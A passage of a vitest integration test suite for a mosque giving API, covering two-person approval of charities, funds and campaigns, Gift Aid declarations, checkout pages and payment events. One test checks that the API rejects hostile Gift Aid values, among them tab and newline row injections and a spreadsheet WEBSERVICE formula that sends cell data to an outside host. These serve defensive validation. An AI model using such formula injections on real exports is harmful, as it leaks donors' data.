import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { atSite, enableModule, insertFinance, insertSession, siteOf } from '@mosque/db/testing';
import { declarationText } from '@mosque/domain';
import { startStandIn, type StandIn, type StandInEvent } from '@mosque/payments/stand-in';
import { createApp } from '../src/app.js';
import { csrfToken } from '../src/http/session.js';
import { IDS, startHarness, type Harness, type SiteKey } from './harness.js';

let h: Harness;
let company: StandIn;
let n = 0;
let ip = '';
type Json = Record<string, unknown>;
/** Monday, 2 pm at the mosque. */
const START = new Date('2027-07-05T14:00:00+01:00');
const MINUTE = 60_000;
const DAY = 86_400_000;
const NORTH = 'acct_Examplea1';
const WEST = 'acct_Examplea2';
const EARLY = 'acct_ExampleEarly';
const NO_KEY = 'acct_ExampleNoKey';
const CHARITY = 'Example Trust (fictional)';
const key = () => ({ 'idempotency-key': `finance-key-${String(++n).padStart(12, '0')}` });
const site = (path: string, mosque: string = IDS.a1) => `/v1/mosques/${mosque}/finance${path}`;
const post = (as: string, path: string, body?: unknown, mosque?: string) =>
  h.call('POST', site(path, mosque), {
    as,
    headers: key(),
    ...(body === undefined ? {} : { body }),
  });
const get = (as: string, path: string, mosque?: string) =>
  h.call('GET', site(path, mosque), { as });
const itemsOf = async (as: string, path: string, mosque?: string) => {
  const res = await get(as, path, mosque);
  expect(res.status, res.text).toBe(200);
  return res.json.items as Json[];
};
const made = async (as: string, path: string, body?: unknown, mosque?: string) => {
  const res = await post(as, path, body, mosque);
  expect(res.status, res.text).toBe(201);
  return res.json;
};
const decide = (as: string, what: string, id: unknown, more: Json = {}, mosque?: string) =>
  post(as, '/decisions', { what, id, result: 'approved', ...more }, mosque);
const approve = async (what: string, id: unknown, more: Json = {}, mosque?: string) => {
  const res = await decide('rev', what, id, more, mosque);
  expect(res.status, res.text).toBe(200);
};
const codeOf = async (p: Promise<{ status: number; json: Json }>) => {
  const { status, json } = await p;
  return [status, json.code];
};

const open = (
  path: string,
  body?: unknown,
  o: { key?: Record<string, string>; slug?: string } = {},
) =>
  h.call(
    body === undefined ? 'GET' : 'POST',
    `/v1/public/mosques/${o.slug ?? 'example-north'}${path}`,
    {
      host: 'public',
      ip,
      ...(body === undefined ? {} : { body }),
      headers: o.key ?? key(),
    },
  );
const DONOR = {
  title: 'Mx',
  firstName: 'Sentinelfirst',
  lastName: 'Sentinel-Last',
  house: '7 Hidden Lane',
  postcode: 'zz1 1zz',
};
const giftAid = (pence: number) => ({ ...DONOR, wording: declarationText(pence, CHARITY) });
const give = async (over: Json = {}) => {
  const res = await open('/gifts', {
    campaignId: fixture.campaign,
    pence: 2500,
    language: 'en',
    giftAid: null,
    ...over,
  });
  expect(res.status, res.text).toBe(201);
  return res.json as { reference: string; url: string };
};
const pageOf = (url: string) => company.session(url.split('/').at(-1) ?? '');
const pagesAsked = () =>
  company.calls.filter((c) => c.what === 'POST /v1/checkout/sessions').length;

const audited = async (action: string) => {
  const { rows } = await h.t.admin.query<{ subject: string; detail: Json }>(
    'select subject, detail from ops.audit where action = $1 order by id',
    [action],
  );
  return rows;
};
const count = async (sql: string, values: unknown[] = []) => {
  const { rows } = await h.t.admin.query<{ n: string }>(`select count(*) as n from ${sql}`, values);
  return Number(rows[0]?.n);
};

/** Change a record that may change once only, so that a test can also put it back. */
const unguarded = async (text: string, values: unknown[]) => {
  const c = await h.t.admin.connect();
  try {
    await c.query('begin');
    await c.query('set local session_replication_role = replica');
    await c.query(text, values);
    await c.query('commit');
  } catch (error) {
    await c.query('rollback');
    throw error;
  } finally {
    c.release();
  }
};

/** How often the worker was told to look at the pages that are open. */
const changes = (mosque: string) =>
  count(`ops.outbox where topic = 'money.changed' and mosque_id = $1`, [mosque]);

/** What the worker does with a signed payment: the gift is paid, and the book has its entry. */
async function pay(reference: string, at: SiteKey = 'a1') {
  const { orgId, mosqueId } = siteOf(at);
  const hash = await h.t.admin.query<{ hash: string }>(
    `select encode(sha256(convert_to($1, 'UTF8')), 'hex') as hash`,
    [reference.replaceAll('-', '')],
  );
  return atSite(
    h.t.admin,
    at,
    async (c) => {
      const now = h.now().toISOString();
      await c.query(`select set_config('app.time', $1, true)`, [now]);
      const { rows } = await c.query<{
        id: string;
        fund_id: string;
        pence: number;
        receipt_no: number;
      }>(
        `update finance.gift set status = 'paid', payment_ref = 'pi_' || replace(id::text, '-', ''), paid_at = $1
         where reference_hash = $2 returning id, fund_id, pence, receipt_no`,
        [now, hash.rows[0]?.hash],
      );
      const [gift] = rows;
      if (!gift) throw new Error('no gift');
      const { rows: entries } = await c.query<{ id: string }>(
        `insert into finance.journal (org_id, mosque_id, kind, source, gift_id, booked_on, posted_at)
         values ($1,$2,'gift',$3,$4,$5,$6) returning id`,
        [
          orgId,
          mosqueId,
          `payment:pi_${gift.id.replaceAll('-', '')}`,
          gift.id,
          now.slice(0, 10),
          now,
        ],
      );
      for (const [account, pence] of [
        ['provider', gift.pence],
        ['donations', -gift.pence],
      ])
        await c.query(
          `insert into finance.line (org_id, mosque_id, journal_id, fund_id, account, pence) values ($1,$2,$3,$4,$5,$6)`,
          [orgId, mosqueId, entries[0]?.id, gift.fund_id, account, pence],
        );
      return { id: gift.id, receiptNo: gift.receipt_no };
    },
    'finance:prepare',
  );
}

/** The clock moves, and everybody signs in again. */
async function goTo(at: Date) {
  h.setNow(at);
  await h.t.admin.query('delete from identity.session');
  for (const who of ['tre', 'rev', 'both', 'admin', 'central'])
    await insertSession(h.t.admin, h.personId(who), who, { at, host: 'staff' });
}

let fixture: Awaited<ReturnType<typeof insertFinance>>;
beforeAll(async () => {
  company = await startStandIn({ accounts: [NORTH, WEST, EARLY], now: () => h.now() });
  h = await startHarness({ at: START, payments: company.settings });
  await h.person('tre', [
    { role: 'treasurer', at: 'a1' },
    { role: 'treasurer', at: 'a2' },
  ]);
  await h.person('rev', [
    { role: 'finance_reviewer', at: 'a1' },
    { role: 'finance_reviewer', at: 'a2' },
  ]);
  await h.person('both', [
    { role: 'treasurer', at: 'a1' },
    { role: 'finance_reviewer', at: 'a1' },
    { role: 'treasurer', at: 'a2' },
    { role: 'finance_reviewer', at: 'a2' },
  ]);
  await h.person('admin', [{ role: 'site_admin', at: 'a1' }]);
  await h.person('central', [
    { role: 'treasurer', at: 'b1' },
    { role: 'finance_reviewer', at: 'b1' },
  ]);
  fixture = await insertFinance(h.t.admin, 'a1', {
    treasurer: h.personId('tre'),
    reviewer: h.personId('rev'),
  });
  await enableModule(h.t.admin, 'a1', 'finance', h.personId('admin'));
}, 120_000);
afterAll(async () => {
  await h.stop();
  await company.close();
});
beforeEach(() => {
  ip = `10.9.${String(Math.floor(++n / 250))}.${String(n % 250)}`;
});

describe('setting up', () => {
  const CHARITY_INPUT = {
    legalName: 'Example Trust West (fictional)',
    register: 'england_wales',
    registerNumber: '0000002',
    hmrcRef: 'ZZ00002',
    providerAccount: WEST,
    bankEnding: '1234',
    authority: 'Minutes of 1 July 2027, item 4 (fictional)',
  };
  const FUND = {
    name: 'General fund',
    kind: 'general',
    rules: 'Running the mosque and its services',
    decidedBy: null,
    decision: null,
    feesFrom: 'itself',
    giftAidTo: 'itself',
  };
  const at = (days: number, time = '18:00') => ({
    date: new Date(START.getTime() + days * DAY).toISOString().slice(0, 10),
    time: { time },
  });

  it('takes two people for the charity, its fund and its campaign, before anybody can give', async () => {
    const west = () => open('/giving', undefined, { slug: 'example-west' });
    expect(await codeOf(west())).toEqual([404, 'not_found']);
    await enableModule(h.t.admin, 'a2', 'finance', h.personId('admin'));
    const page = async () => (await west()).json;
    expect(await page()).toEqual({ test: true, charity: null, campaigns: [] });

    const charity = await made('tre', '/charities', CHARITY_INPUT, IDS.a2);
    expect(charity).toMatchObject({ result: null, mine: true, connected: true, endedAt: null });
    expect((await itemsOf('rev', '/charities', IDS.a2))[0]).toMatchObject({ mine: false });
    expect(await codeOf(post('tre', '/charities', CHARITY_INPUT, IDS.a2))).toEqual([
      409,
      'charity_waiting',
    ]);
    // No charity is approved yet, so the book is neither test nor real, and nothing is in it.
    expect(await codeOf(post('tre', '/claims', undefined, IDS.a2))).toEqual([
      409,
      'gift_aid_not_offered',
    ]);
    // The treasurer cannot check anything, and nobody can check their own work.
    expect(await codeOf(decide('tre', 'charity', charity.id, {}, IDS.a2))).toEqual([
      403,
      'forbidden',
    ]);
    expect((await page()).charity).toBeNull();
    await approve('charity', charity.id, {}, IDS.a2);
    expect(await codeOf(decide('both', 'charity', charity.id, {}, IDS.a2))).toEqual([
      409,
      'already_decided',
    ]);
    expect((await page()).charity).toEqual({
      name: CHARITY_INPUT.legalName,
      register: 'england_wales',
      registerNumber: '0000002',
    });

    const fund = await made('tre', '/funds', FUND, IDS.a2);
    const campaign = {
      fundId: fund.id,
      title: 'New carpet',
      about: 'A fictional campaign for testing',
      leastPence: 500,
      mostPence: 50_000,
      opens: at(0, '09:00'),
      closes: at(30),
    };
    expect(await codeOf(post('tre', '/campaigns', campaign, IDS.a2))).toEqual([
      409,
      'fund_not_open',
    ]);
    await approve('fund', fund.id, {}, IDS.a2);
    const added = await made('both', '/campaigns', campaign, IDS.a2);
    expect(added).toMatchObject({ state: 'waiting', opensAt: START.toISOString() });
    expect(await codeOf(decide('both', 'campaign', added.id, {}, IDS.a2))).toEqual([
      409,
      'another_person',
    ]);
    expect((await page()).campaigns).toEqual([]);
    await approve('campaign', added.id, {}, IDS.a2);
    expect((await page()).campaigns).toEqual([
      {
        id: added.id,
        title: 'New carpet',
        about: 'A fictional campaign for testing',
        closesAt: '2027-08-04T17:00:00.000Z',
        leastPence: 500,
        mostPence: 50_000,
        fund: { name: 'General fund', kind: 'general', rules: FUND.rules, decidedBy: null },
        feesFrom: null,
        giftAidTo: 'General fund',
      },
    ]);
    expect((await audited('campaign.decided')).at(-1)).toMatchObject({
      subject: added.id,
      detail: { result: 'approved' },
    });

    // Without a reference from HMRC the page offers no Gift Aid, whatever the fund says.
    const none = await made('tre', '/charities', { ...CHARITY_INPUT, hmrcRef: null }, IDS.a2);
    await approve('charity', none.id, {}, IDS.a2);
    expect((await page()).campaigns).toMatchObject([{ id: added.id, giftAidTo: null }]);
    const start = open(
      '/gifts',
      {
        campaignId: added.id,
        pence: 500,
        language: 'en',
        giftAid: { ...DONOR, wording: declarationText(500, CHARITY_INPUT.legalName) },
      },
      { slug: 'example-west' },
    );
    expect(await codeOf(start)).toEqual([409, 'gift_aid_not_offered']);
    const back = await made('tre', '/charities', CHARITY_INPUT, IDS.a2);
    await approve('charity', back.id, {}, IDS.a2);
  });

  it('shows a campaign only between its start and its end', async () => {
    const shown = async (now: Date) => {
      h.setNow(now);
      const { campaigns } = (await open('/giving')).json as { campaigns: Json[] };
      return campaigns.length;
    };
    const { rows } = await h.t.admin.query<{ opens_at: Date; closes_at: Date }>(
      'select opens_at, closes_at from finance.campaign where id = $1',
      [fixture.campaign],
    );
    const { opens_at: from = START, closes_at: to = START } = rows[0] ?? {};
    expect(await shown(new Date(from.getTime() - 1))).toBe(0);
    expect(await shown(from)).toBe(1);
    expect(await shown(new Date(to.getTime() - 1))).toBe(1);
    expect(await shown(to)).toBe(0);
    h.setNow(START);
  });

  it('takes no gift while the server has no key for the account', async () => {
    const who = { treasurer: h.personId('central'), reviewer: h.personId('rev') };
    const made = await insertFinance(h.t.admin, 'b1', who);
    await enableModule(h.t.admin, 'b1', 'finance', h.personId('admin'));
    const o = { slug: 'example-central' };
    expect((await open('/giving', undefined, o)).json).toMatchObject({
      charity: null,
      campaigns: [],
    });
    const body = { campaignId: made.campaign, pence: 500, language: 'en', giftAid: null };
    expect(await codeOf(open('/gifts', body, o))).toEqual([409, 'giving_closed']);
    expect(
      await count('finance.gift where campaign_id = $1 and pence = 500', [made.campaign]),
    ).toBe(0);
  });

  it('asks who decided the rules of a zakat or restricted fund, and shows them to everybody', async () => {
    for (const kind of ['zakat', 'restricted']) {
      const none = await post('tre', '/funds', { ...FUND, kind });
      expect([none.status, none.json.code]).toEqual([422, 'decision_needed']);
      const half = await post('tre', '/funds', { ...FUND, kind, decidedBy: 'Example Scholar' });
      expect(half.json.issues).toMatchObject([{ path: 'decision' }]);
    }
    const { campaigns, charity } = (await open('/giving')).json as {
      campaigns: Json[];
      charity: Json;
    };
    expect(charity.name).toBe(CHARITY);
    expect(campaigns).toMatchObject([
      {
        fund: { kind: 'zakat', decidedBy: 'Example Scholar (fictional)' },
        feesFrom: 'General fund',
        giftAidTo: 'General fund',
      },
    ]);
  });

  it('refuses a second mosque on one payment account, and another charity in one book', async () => {
    const taken = await made(
      'tre',
      '/charities',
      { ...CHARITY_INPUT, providerAccount: NORTH },
      IDS.a2,
    );
    expect(await codeOf(decide('rev', 'charity', taken.id, {}, IDS.a2))).toEqual([
      409,
      'account_in_use',
    ]);
    expect(await codeOf(decide('rev', 'charity', taken.id, { result: 'refused' }, IDS.a2))).toEqual(
      [400, 'invalid_request'],
    );
    const no = { result: 'refused', reason: 'This account belongs to North' };
    expect((await decide('rev', 'charity', taken.id, no, IDS.a2)).status).toBe(200);
    expect((await itemsOf('tre', '/charities', IDS.a2))[0]).toMatchObject({
      result: 'refused',
      reason: no.reason,
      reviewedBy: 'Person rev',
    });
    const other = await made(
      'tre',
      '/charities',
      { ...CHARITY_INPUT, registerNumber: '0000009' },
      IDS.a2,
    );
    expect(await codeOf(decide('rev', 'charity', other.id, {}, IDS.a2))).toEqual([
      409,
      'other_charity',
    ]);
    await decide('rev', 'charity', other.id, no, IDS.a2);
  });

  it('checks the time and the limits of a campaign', async () => {
    const campaign = {
      fundId: fixture.zakat,
      title: 'Short one',
      about: 'A fictional campaign for testing',
      leastPence: 500,
      mostPence: 400,
      opens: at(1),
      closes: at(2),
    };
    expect(await codeOf(post('tre', '/campaigns', campaign))).toEqual([422, 'invalid_limits']);
    for (const closes of [at(1), at(400), at(-1)])
      expect(
        await codeOf(post('tre', '/campaigns', { ...campaign, mostPence: 900, closes })),
      ).toEqual([422, 'invalid_time']);
    // The night the clocks go forward has no such time.
    const night = { date: '2028-03-26', time: { time: '01:30' } };
    expect(
      (await post('tre', '/campaigns', { ...campaign, mostPence: 900, closes: night })).json.issues,
    ).toMatchObject([{ path: 'closes.time' }]);
  });

  it('gives the same record for the same key, and refuses the key for something else', async () => {
    const headers = key();
    const send = (body: unknown) => h.call('POST', site('/funds'), { as: 'tre', headers, body });
    const first = await send({ ...FUND, name: 'Winter food' });
    const again = await send({ ...FUND, name: 'Winter food' });
    expect(again.json.id).toBe(first.json.id);
    expect(await codeOf(send({ ...FUND, name: 'Summer food' }))).toEqual([
      409,
      'idempotency_conflict',
    ]);
    const no = { result: 'refused', reason: 'Only a test' };
    await decide('rev', 'fund', first.json.id, no);
  });

  it('counts what waits, and says it to both', async () => {
    const before = (await get('rev', '')).json.toCheck as Json;
    const waits = await made('tre', '/funds', { ...FUND, name: 'Waiting fund' });
    for (const who of ['tre', 'rev']) {
      const { json } = await get(who, '');
      expect(json.toCheck).toMatchObject({ fund: Number(before.fund) + 1 });
      expect(json).toMatchObject({ test: true, charity: { legalName: CHARITY } });
    }
    await decide('rev', 'fund', waits.id, { result: 'refused', reason: 'Only a test' });
  });

  it('pages through its lists', async () => {
    const all = await itemsOf('tre', '/funds?limit=100');
    const seen: unknown[] = [];
    let cursor = '';
    do {
      const { json } = await get('tre', `/funds?limit=1${cursor && `&cursor=${cursor}`}`);
      seen.push(...(json.items as Json[]).map((f) => f.id));
      cursor = (json.nextCursor ?? '') as string;
    } while (cursor);
    expect(seen).toEqual(all.map((f) => f.id));
    expect(all.length).toBeGreaterThan(2);
  });
});

describe('giving', () => {
  it('opens the payment company’s page with the amount, the purpose and the charity', async () => {
    const { reference, url } = await give({ pence: 12_345, giftAid: giftAid(12_345) });
    expect(reference).toMatch(/^([2-9A-HJ-NP-Z]{4}-){2}[2-9A-HJ-NP-Z]{4}$/);
    const page = pageOf(url);
    expect(page).toMatchObject({ amount_total: 12_345, currency: 'gbp', status: 'open' });
    expect(page.purpose).toBe(`Zakat at Example Mosque (Zakat), ${CHARITY}, Example North Mosque`);
    expect(page.success_url).toBe('http://localhost:3000/m/example-north/give/thanks');
    // They learn nothing about who declared Gift Aid, and never get the reference.
    const sent = JSON.stringify(company.calls);
    for (const word of ['Sentinel', 'Hidden', 'ZZ1', reference, reference.replaceAll('-', '')])
      expect(sent).not.toContain(word);
  });

  it('gives one page for the same form sent twice, even at once', async () => {
    const same = key();
    const body = { campaignId: fixture.campaign, pence: 700, language: 'ur', giftAid: null };
    const before = await count('finance.gift');
    // Hold the campaign, so that all three arrive before one of them is stored.
    const hold = await h.t.admin.connect();
    let way;
    try {
      await hold.query('begin');
      await hold.query('select from finance.campaign where id = $1 for update', [fixture.campaign]);
      way = Promise.all([1, 2, 3].map(() => open('/gifts', body, { key: same })));
      // Not asked inside the transaction above, which would see the same answer for ever.
      await vi.waitFor(async () => {
        expect(
          await count(
            `pg_stat_activity where datname = current_database() and wait_event_type = 'Lock'`,
          ),
        ).toBe(3);
      });
    } finally {
      await hold.query('rollback');
      hold.release();
    }
    const all = await way;
    const again = await open('/gifts', body, { key: same });
    const answers = new Set([...all, again].map((r) => r.text));
    expect([...answers], [...answers].join()).toHaveLength(1);
    expect(all[0]?.status).toBe(201);
    expect(await count('finance.gift')).toBe(before + 1);
  });

  it('keeps the exact words of the declaration, and refuses any others', async () => {
    const start = (pence: number, aid: unknown) =>
      open('/gifts', { campaignId: fixture.campaign, pence, language: 'en', giftAid: aid });
    expect(await codeOf(start(3000, giftAid(3001)))).toEqual([409, 'wording_changed']);
    expect(await codeOf(start(3000, { ...giftAid(3000), wording: 'I agree' }))).toEqual([
      409,
      'wording_changed',
    ]);
    for (const wrong of [
      { postcode: 'LS6' },
      { firstName: '=SUM(A1)' },
      { lastName: ' ' },
      { house: 'x'.repeat(41) },
    ])
      expect(await codeOf(start(3000, { ...giftAid(3000), ...wrong }))).toEqual([
        400,
        'invalid_request',
      ]);
    const { reference } = await give({ pence: 3000, giftAid: giftAid(3000) });
    const found = await open('/gifts/status', { reference });
    expect(found.json.giftAid).toEqual({
      wording: declarationText(3000, CHARITY),
      givenAt: START.toISOString(),
      withdrawnAt: null,
    });
    const { rows } = await h.t.admin.query(
      'select postcode from finance.declaration where first_name = $1',
      [DONOR.firstName],
    );
    expect(rows[0]).toEqual({ postcode: 'ZZ1 1ZZ' });
  });

  it('refuses an amount outside the limits, and a campaign that is not there', async () => {
    const start = (over: Json) =>
      open('/gifts', {
        campaignId: fixture.campaign,
        pence: 500,
        language: 'en',
        giftAid: null,
        ...over,
      });
    expect(await codeOf(start({ pence: 99 }))).toEqual([400, 'invalid_request']);
    expect(await codeOf(start({ pence: 1_000_001 }))).toEqual([400, 'invalid_request']);
    expect(await codeOf(start({ pence: 10.5 }))).toEqual([400, 'invalid_request']);
    expect(await codeOf(start({ campaignId: IDS.a1 }))).toEqual([409, 'campaign_closed']);
    expect(await codeOf(start({ card: '4242424242424242' }))).toEqual([400, 'invalid_request']);
  });

  it('opens nothing after a stop, not even for a form that was on its way', async () => {
    const [west] = await itemsOf('tre', '/campaigns', IDS.a2);
    const told = await changes(IDS.a2);
    const body = { campaignId: west?.id, pence: 900, language: 'en', giftAid: null };
    const same = key();
    const o = { slug: 'example-west', key: same };
    const first = await open('/gifts', body, o);
    expect(first.status, first.text).toBe(201);
    // It is stopped while the company is still answering the second person.
    const late = { ...o, key: key() };
    const asked = company.calls.length;
    const way = open('/gifts', body, late);
    const stop = (async () => {
      while (company.calls.length === asked) await new Promise((r) => setTimeout(r, 1));
      return post('rev', `/campaigns/${String(west?.id)}/stop`, undefined, IDS.a2);
    })();
    const [second, stopped] = await Promise.all([way, stop]);
    expect(stopped.json).toMatchObject({ state: 'stopped', stoppedBy: 'Person rev' });
    if (second.status === 201) expect(pageOf(second.json.url as string).status).toBe('open');
    else expect([second.status, second.json.code]).toEqual([409, 'campaign_closed']);

    const pages = pagesAsked();
    expect(await codeOf(open('/gifts', body, { slug: 'example-west' }))).toEqual([
      409,
      'campaign_closed',
    ]);
    expect(await codeOf(open('/gifts', body, o))).toEqual([409, 'campaign_closed']);
    expect(pagesAsked()).toBe(pages);
    expect((await open('/giving', undefined, { slug: 'example-west' })).json.campaigns).toEqual([]);
    // The worker is told, so that it can close the pages that are still open.
    expect(await changes(IDS.a2)).toBe(told + 1);
    // A stop stays as it is.
    const twice = await post('tre', `/campaigns/${String(west?.id)}/stop`, undefined, IDS.a2);
    expect(twice.json).toMatchObject({ stoppedBy: 'Person rev' });
    expect(await audited('campaign.stopped')).toHaveLength(1);
  });

  it.each([
    ['for the first time', false],
    ['for the second time', true],
  ])('closes the page again when the campaign stopped while it was opened %s', async (_, again) => {
    const [fund] = await itemsOf('tre', '/funds', IDS.a2);
    const campaign = await made(
      'tre',
      '/campaigns',
      {
        fundId: fund?.id,
        title: 'Stopped halfway',
        about: 'A fictional campaign for testing',
        leastPence: 100,
        mostPence: 900,
        opens: { date: '2027-07-05', time: { time: '14:00' } },
        closes: { date: '2027-07-06', time: { time: '14:00' } },
      },
      IDS.a2,
    );
    await approve('campaign', campaign.id, {}, IDS.a2);
    const body = { campaignId: campaign.id, pence: 900, language: 'en', giftAid: null };
    const o = { slug: 'example-west', key: key() };
    if (again) expect((await open('/gifts', body, o)).status).toBe(201);
    // The company is slow: its first two answers fail, and the library waits before each new try.
    company.fail({ status: 500, code: 'slow' }, { status: 500, code: 'slow' });
    const asked = company.calls.length;
    const way = open('/gifts', body, o);
    while (company.calls.length === asked) await new Promise((r) => setTimeout(r, 1));
    await post('tre', `/campaigns/${String(campaign.id)}/stop`, undefined, IDS.a2);
    expect(await codeOf(way)).toEqual([409, 'campaign_closed']);
    const last = company.calls.at(-1);
    expect(last?.what).toMatch(/^POST \/v1\/checkout\/sessions\/cs_test_\w+\/expire$/);
    expect(company.session(last?.what.split('/')[4] ?? '').status).toBe('expired');
  });

  it('says so when the payment company does not answer, and lets the same form try again', async () => {
    const same = key();
    const body = { campaignId: fixture.campaign, pence: 800, language: 'en', giftAid: null };
    company.fail(...[1, 2, 3].map(() => ({ status: 500, code: 'api_down' })));
    const down = await open('/gifts', body, { key: same });
    expect([down.status, down.json.code]).toEqual([503, 'payments_unavailable']);
    expect(down.text).not.toMatch(/api_down|Refused/);
    expect((await open('/gifts', body, { key: same })).status).toBe(201);
    // Later than that, the company would open no page that ends in time.
    h.advance(5 * MINUTE);
    const late = await open('/gifts', body, { key: same });
    expect(late.status, 'a page that is open stays open').toBe(201);
    company.fail(...[1, 2, 3].map(() => ({ status: 500, code: 'api_down' })));
    const other = key();
    await open('/gifts', body, { key: other });
    h.advance(5 * MINUTE);
    expect(await codeOf(open('/gifts', body, { key: other }))).toEqual([409, 'page_over']);
    h.advance(30 * MINUTE);
    expect(await codeOf(open('/gifts', body, { key: same }))).toEqual([409, 'page_over']);
    h.setNow(START);
  });

  it('says that nothing was paid only when that is known', async () => {
    const body = { pence: 1200, language: 'en', giftAid: null };
    const campaign = await made('tre', '/campaigns', {
      fundId: fixture.zakat,
      title: 'Stopped after a gift',
      about: 'A fictional campaign for testing',
      leastPence: 100,
      mostPence: 9000,
      opens: { date: '2027-07-05', time: { time: '14:00' } },
      closes: { date: '2027-07-20', time: { time: '14:00' } },
    });
    await approve('campaign', campaign.id);
    /** Somebody opens the page, and pays or not. No signed message has arrived. */
    const opened = async (campaignId: unknown, pays: boolean) => {
      const same = key();
      const { json } = await open('/gifts', { ...body, campaignId }, { key: same });
      const page = pageOf(String(json.url));
      if (pays) await company.pay(page.id, { quiet: true });
      return { page: page.id, again: () => open('/gifts', { ...body, campaignId }, { key: same }) };
    };
    const [paid, left] = [await opened(campaign.id, true), await opened(campaign.id, false)];
    const [late, unseen] = [
      await opened(fixture.campaign, true),
      await opened(fixture.campaign, false),
    ];
    const silent = () => {
      company.fail(...Array.from({ length: 3 }, () => ({ status: 500, code: 'api_down' })));
    };
    // The company does not answer, so nobody knows. The page is left as it is.
    silent();
    expect(await codeOf(unseen.again())).toEqual([409, 'maybe_paid']);
    expect(company.session(unseen.page).status).toBe('open');

    await post('tre', `/campaigns/${String(campaign.id)}/stop`);
    expect(await codeOf(paid.again())).toEqual([409, 'maybe_paid']);
    // This page could be closed, so nobody paid on it, and nobody will.
    expect(await codeOf(left.again())).toEqual([409, 'campaign_closed']);
    expect(company.session(left.page).status).toBe('expired');
    expect(await codeOf(left.again()), 'and once more').toEqual([409, 'campaign_closed']);

    h.advance(36 * MINUTE);
    const answer = await late.again();
    expect([answer.status, answer.json.code]).toEqual([409, 'maybe_paid']);
    expect(answer.json.detail).not.toMatch(/nothing was paid/i);
    silent();
    expect(await codeOf(unseen.again()), 'over, and no answer').toEqual([409, 'maybe_paid']);
    h.setNow(START);
  }, 20_000);

  it('sends nobody back to a page when the fund, the charity or the mosque has closed', async () => {
    const body = { campaignId: fixture.campaign, pence: 1300, language: 'en', giftAid: null };
    const opened = async () => {
      const same = key();
      const { json } = await open('/gifts', body, { key: same });
      return {
        reference: String(json.reference),
        page: pageOf(String(json.url)).id,
        again: () => open('/gifts', body, { key: same }),
      };
    };
    // The fund of the campaign, and the fund that pays its fees.
    for (const fundId of [fixture.zakat, fixture.general]) {
      const left = await opened();
      const close = (at: Date | null) =>
        unguarded('update finance.fund set closed_at = $1 where id = $2', [at, fundId]);
      await close(h.now());
      try {
        expect(await codeOf(left.again()), fundId).toEqual([409, 'campaign_closed']);
      } finally {
        await close(null);
      }
    }

    // Two people paid. A signed message came for one of them, and then the charity's account ends.
    const paid = await opened();
    await company.pay(paid.page, { quiet: true });
    const known = await opened();
    await pay(known.reference);
    const end = (at: Date | null) =>
      unguarded(
        `update finance.recipient set ended_at = $1 where mosque_id = $2 and result = 'approved'`,
        [at, IDS.a1],
      );
    await end(h.now());
    try {
      expect(await codeOf(paid.again())).toEqual([409, 'maybe_paid']);
      expect(await codeOf(known.again()), 'in the book').toEqual([409, 'gift_finished']);
    } finally {
      await end(null);
    }

    // The mosque is suspended. A gift that is in the book is known, and the other one is not.
    const booked = await opened();
    await company.pay(booked.page, { quiet: true });
    await pay(booked.reference);
    const status = (to: string) =>
      h.t.admin.query('update registry.mosque set status = $1 where id = $2', [to, IDS.a1]);
    await status('suspended');
    try {
      expect(await codeOf(paid.again())).toEqual([409, 'maybe_paid']);
      expect(await codeOf(booked.again())).toEqual([403, 'suspended']);
    } finally {
      await status('listed');
    }
  });

  it('takes nothing for Gift Aid that would start another cell or row at HMRC', async () => {
    const before = await count('finance.gift');
    for (const bad of [
      { house: '7\tLS6 2AB\t\t\t05/07/27\t9000' },
      { house: '7\nMr\tAnn' },
      { firstName: 'Ann\u2028Mr' },
      { lastName: 'Be\u0085' },
      { title: 'Mr\r' + 'x' },
      { house: '4242 4242 4242 4242' },
      { house: '4242.4242.4242.4242' },
      // A spreadsheet reads on to the next quotation mark, over the end of the row.
      { house: '"=WEBSERVICE(""http://example.org/""&A2)"' },
      { firstName: '"1' },
      { lastName: '＝1+1' },
    ])
      expect(
        await codeOf(
          open('/gifts', {
            campaignId: fixture.campaign,
            pence: 2500,
            language: 'en',
            giftAid: { ...giftAid(2500), ...bad },
          }),
        ),
        JSON.stringify(bad),
      ).toEqual([400, 'invalid_request']);
    expect(await count('finance.gift')).toBe(before);
  });

  it('opens no second page for a gift that is finished', async () => {
    const o = { key: key() };
    const body = { campaignId: fixture.campaign, pence: 1500, language: 'en', giftAid: null };
    const { reference } = (await open('/gifts', body, o)).json as { reference: string };
    await pay(reference);
    const pages = pagesAsked();
    expect(await codeOf(open('/gifts', body, o))).toEqual([409, 'gift_finished']);
    expect(pagesAsked()).toBe(pages);
  });

  it('shows one gift to whoever holds its reference, and says nothing about the donor', async () => {
    const { reference } = await give({ pence: 2000, giftAid: giftAid(2000) });
    const look = (reference: string) => open('/gifts/status', { reference });
    expect((await look(reference)).json).toMatchObject({
      state: 'started',
      paidAt: null,
      receiptNo: null,
    });
    const { receiptNo } = await pay(reference);
    const found = await look(` ${reference.toLowerCase().replaceAll('-', ' ')} `);
    expect(found.json).toMatchObject({
      state: 'paid',
      test: true,
      pence: 2000,
      returnedPence: 0,
      receiptNo,
      campaign: 'Zakat at Example Mosque',
      fund: 'Zakat',
      charity: { name: CHARITY },
    });
    expect(found.text).not.toMatch(/Sentinel|Hidden|ZZ1/);
    expect(found.headers['cache-control']).toBe('no-store');
    expect(await codeOf(look('2222-2222-2222'))).toEqual([404, 'not_found']);
    expect(await codeOf(look('nothing'))).toEqual([400, 'invalid_request']);
    // The reference of one mosque opens nothing at another one.
    expect(await codeOf(open('/gifts/status', { reference }, { slug: 'example-west' }))).toEqual([
      404,
      'not_found',
    ]);
  });

  it('counts tries by address', async () => {
    let status = 0;
    for (let i = 0; i < 61; i++)
      status = (await open('/gifts/status', { reference: '2222-2222-2222' })).status;
    expect(status).toBe(429);
    expect((await open('/giving')).status).toBe(200);
  });
});

describe('a message from the payment company', () => {
  const send = (
    account: string,
    event: StandInEvent,
    o: { secret?: string; at?: number; body?: string; host?: 'public' | 'staff' } = {},
  ) => {
    const { body, signature } = company.sign(account, event, o);
    return h.call('POST', `/v1/payments/${account}/events`, {
      host: o.host ?? 'public',
      body: o.body ?? body,
      headers: { 'content-type': 'application/json; charset=utf-8', 'stripe-signature': signature },
    });
  };
  const stored = (id: string) => count('finance.event where id = $1', [id]);
  const told = () => count(`ops.outbox where topic = 'money.arrived'`);

  it('is kept once, with facts only, however often it comes', async () => {
    const { url } = await give({ pence: 2600 });
    const event = await company.pay(pageOf(url).id, { quiet: true });
    const before = await told();
    const answers = await Promise.all([1, 2, 3].map(() => send(NORTH, event)));
    expect(answers.map((a) => a.status)).toEqual([200, 200, 200]);
